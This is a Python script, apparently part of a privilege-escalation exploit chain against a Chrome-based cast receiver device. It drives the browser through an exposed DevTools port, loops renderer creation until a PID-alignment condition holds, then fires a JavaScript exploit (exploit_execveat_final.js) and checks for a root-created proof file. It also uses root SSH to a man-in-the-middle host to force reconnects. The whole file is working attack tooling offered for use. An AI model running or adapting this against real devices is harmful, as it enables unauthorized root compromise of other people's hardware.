#!/usr/bin/env python3
"""Alignment hunter.

Facts this is built on (measured, see notes F66/F67):
 - P (renderer inner PID) and G (renderer outer TGID) are frozen for a live renderer;
   only a NEW renderer gets a new (P,G), so gap=(P-G) mod 4096 only changes on creation.
 - The https receiver renderer is persistent; navigating back to it returns the SAME
   P (3107), so RECV->FILE is the cheap way to mint one new renderer per cycle.
 - dgap = outer-only PIDs burned per creation, measured 2..36 (median ~9).
 - Therefore gap descends monotonically and landing on exactly 0 is a renewal-process
   hit with probability ~1/E[dgap]. Expected cost: a few passes, so this must run long.
"""
import subprocess, re, json, time, sys
IP='192.168.9.96'
RECV='https://cast.001060.xyz/receiver.html'
FILE='file:///data/chrome/'
FINAL='/tmp/exploit_execveat_final.js'
LOG='/tmp/hunt.log'
def run(c,t=40):
    try: return subprocess.run(c,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def say(s):
    print(s,flush=True)
    with open(LOG,'a') as f: f.write(s+'\n')
def cdp_ok(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs(n=5):
    for _ in range(n):
        out=run("timeout 12 node /tmp/getprocessinfo.mjs",13)
        try:
            j=json.loads(out.strip().splitlines()[-1])
            if j: return j
        except Exception: pass
        time.sleep(0.2)
    return None
def burn(ms=900):
    run('timeout 25 node /tmp/cdp_eval.mjs "(function(){var t=Date.now(),s=0;while(Date.now()-t<%d){s+=Math.sqrt(s+1)}return s})()"'%ms,26)
def innerP(n=14):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))>>16
        time.sleep(0.12)
    return None
def measure():
    s1=procs()
    if not s1: return None
    burn(); P=innerP(); s2=procs()
    if not s2 or P is None: return None
    best=None;bd=0
    for a in s2:
        if a['type']!='renderer': continue
        o=[x for x in s1 if x['id']==a['id']]
        d=a['cpuTime']-(o[0]['cpuTime'] if o else 0)
        if d>bd: bd=d;best=a['id']
    if best is None or bd<0.2: return None
    return {'P':P,'G':best,'gap':(P-best)%4096}
def nav(u): return run("timeout 20 node /tmp/lstmp.mjs '%s' >/dev/null 2>&1"%u,21)
def recover():
    say('  [recover 9222]')
    run('ssh -o BatchMode=yes -o ConnectTimeout=8 root@192.168.9.72 \'L=/home/tkiethuynh/mitm/mitm.log; n0=$(grep -c FAIL_CONN $L); touch /home/tkiethuynh/mitm/fail_conn; for i in $(seq 1 20); do sleep 2; n=$(grep -c FAIL_CONN $L); [ $((n-n0)) -ge 4 ] && break; done; sleep 2; rm -f /home/tkiethuynh/mitm/fail_conn\' >/dev/null 2>&1',80)
    run('timeout 30 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',32)
    for _ in range(20):
        time.sleep(0.6)
        if cdp_ok(): return True
    return False
def proof():
    out=run("timeout 18 node /tmp/list_dir2.mjs 'file:///data/' 1300 noback",19)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return [n for n in d['names'] if n=='root_id']
    except Exception: return None
def fire():
    return run('timeout 25 node /tmp/cdp_eval.mjs "$(cat %s)"'%FINAL,26).strip()[-220:]
if __name__=='__main__':
    budget=float(sys.argv[1]) if len(sys.argv)>1 else 14400
    end=time.time()+budget
    if not cdp_ok() and not recover(): say('no cdp'); sys.exit(1)
    nav(RECV)
    cyc=0; best=9999; fails=0
    while time.time()<end:
        if not cdp_ok():
            if not recover(): say('lost'); sys.exit(1)
            nav(RECV)
        cyc+=1
        nav(FILE)                 # mint one new renderer
        m=measure()
        if not m:
            fails+=1
            say('c%-5d measure-fail (%d)'%(cyc,fails))
            if fails%5==0: recover()
            nav(RECV); continue
        fails=0
        gap=m['gap']
        if gap<best: best=gap
        say('c%-5d P=%d G=%d gap=%d best=%d'%(cyc,m['P'],m['G'],gap,best))
        if gap==0:
            say('*** gap==0 -> FIRE ***')
            out=fire(); say('fire: '+str(out))
            time.sleep(6)
            if not cdp_ok(): recover()
            p=proof(); say('proof /data/root_id: '+str(p))
            json.dump({'P':m['P'],'G':m['G'],'fire':out,'proof':p},open('/tmp/hit.json','w'))
            sys.exit(0 if p else 3)
        nav(RECV)                 # cheap reset; returns the frozen https renderer
    say('budget done cyc=%d best=%d'%(cyc,best))
